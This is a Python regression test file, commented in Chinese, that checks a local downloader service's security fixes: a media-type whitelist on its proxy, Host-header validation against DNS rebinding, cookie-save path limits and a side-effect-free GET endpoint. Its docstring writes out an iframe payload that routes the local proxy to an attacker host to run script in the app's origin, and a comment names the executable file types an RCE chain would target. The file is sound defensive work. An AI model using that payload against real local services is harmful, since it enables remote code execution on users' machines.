"""第一批安全修复回归（2026-10-20 全项目审查）

四件事，全部对着「恶意网页把请求打进本地 8765」的威胁模型：

1. **media/proxy 内容型白名单**（P0-A，实测可利用的零点击 RCE 链起点）
   原实现把上游任意 Content-Type 原样内联回传。恶意网页嵌
   `<iframe src="http://127.0.0.1:8765/api/media/proxy?url=http://evil.com/x.html">`
   → HTML 在应用源内渲染 → JS 同源调用全部本地 API。
2. **Host 校验中间件**（P1，DNS rebinding）+ 全局 nosniff。
3. **cookies/save 路径约束**（P1，实测任意路径写 = RCE 链落点）。
4. **GET download-dir-info 无副作用**（P1，实测 GET 建目录）。
"""

import re
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
SERVER = (ROOT / "server.py").read_text(encoding="utf-8")
UTILS = (ROOT / "downloadkit" / "utils.py").read_text(encoding="utf-8")

# proxy 白名单那段函数体
PROXY_BODY = SERVER.split("async def media_proxy")[1].split("\n@app.")[0]
COOKIE_SAVE_BODY = SERVER.split("async def api_cookies_save")[1].split("\n@app.")[0]


# ---------------- 1. media/proxy 内容型白名单 ----------------

def test_proxy_whitelists_only_media_types():
    """只有 video/audio/image 开头的 Content-Type 能以内联类型回传"""
    assert 'startswith(("video/", "audio/", "image/"))' in PROXY_BODY, \
        "没有 media-type 白名单判断"


def test_proxy_demotes_others_to_octet_stream():
    """非媒体类型一律按 application/octet-stream 返回（浏览器不渲染）"""
    assert '"application/octet-stream"' in PROXY_BODY, \
        "非媒体类型没有降级为 octet-stream"


def test_proxy_never_blindly_trusts_upstream_ct():
    """不能再出现『原样取上游 Content-Type 当响应类型』的老写法"""
    code = re.sub(r"#[^\n]*", "", PROXY_BODY)
    # 老代码：media_type = resp.headers.get("content-type", "video/mp4")
    assert 'media_type = resp.headers.get("content-type"' not in code, \
        "又直接把上游 Content-Type 当响应类型了"


def test_proxy_logs_blocked_content_type():
    """拦截要留日志（排查「为什么播放不了」要有线索）"""
    assert re.search(r"拦截非媒体 Content-Type", PROXY_BODY), \
        "拦截分支没打日志"


# ---------------- 2. Host 校验 + nosniff ----------------

def test_local_only_middleware_exists():
    assert "class LocalOnlyMiddleware" in SERVER, "缺 Host 校验中间件"
    assert "_ALLOWED_HOSTS" in SERVER


def test_host_check_covers_loopback_variants():
    """127.0.0.1 / localhost / [::1] 都要放行（run.py 换端口也不误伤）"""
    m = re.search(r"_ALLOWED_HOSTS\s*=\s*\{([^}]+)\}", SERVER)
    assert m, "找不到白名单定义"
    hosts = m.group(1)
    for h in ('"127.0.0.1"', '"localhost"', '"::1"'):
        assert h in hosts, f"白名单缺 {h}"
    # 只校验主机名不校验端口（find_available_port 会顺延端口）
    body = SERVER.split("class LocalOnlyMiddleware")[1].split("class ")[0]
    assert 'split(":")[0]' in body, "Host 校验要剥掉端口"


def test_rejected_host_returns_403():
    body = SERVER.split("class LocalOnlyMiddleware")[1].split("class ")[0]
    assert "403" in body, "非本机 Host 没有 403"


def test_nosniff_on_all_responses():
    """全局响应都带 X-Content-Type-Options: nosniff（纵深防御）"""
    body = SERVER.split("class LocalOnlyMiddleware")[1].split("class ")[0]
    assert 'X-Content-Type-Options' in body and "nosniff" in body, \
        "中间件没加 nosniff"


# ---------------- 3. cookies/save 路径约束 ----------------

def test_cookies_save_restricts_to_cookies_dir():
    assert "cookies_root" in COOKIE_SAVE_BODY, "没有 cookies 目录锚点"
    assert "relative_to" in COOKIE_SAVE_BODY, "没用 relative_to 做越界检查"


def test_cookies_save_rejects_executable_extensions():
    """只允许 .txt —— .bat/.hta/.vbs 是 RCE 链的落点后缀"""
    assert ".txt" in COOKIE_SAVE_BODY and "suffix" in COOKIE_SAVE_BODY, \
        "没有扩展名校验"


def test_cookies_save_rejects_outside_path():
    assert "400" in COOKIE_SAVE_BODY, "越界路径没有 400"


# ---------------- 4. GET 无副作用 ----------------

def test_validate_download_dir_has_create_flag():
    assert "create: bool = True" in UTILS, "validate_download_dir 没有 create 参数"


def test_get_endpoint_passes_create_false():
    body = SERVER.split("async def api_settings_download_dir_info")[1].split("\n@app.")[0]
    assert "create=False" in body, "GET 端点还带创建副作用"


def test_probe_mode_checks_parent_writable():
    """探测模式：目录不存在时看最近已存在祖先的可写性，不创建"""
    assert "_parent_writable" in UTILS, "缺探测模式的父目录可写性检查"
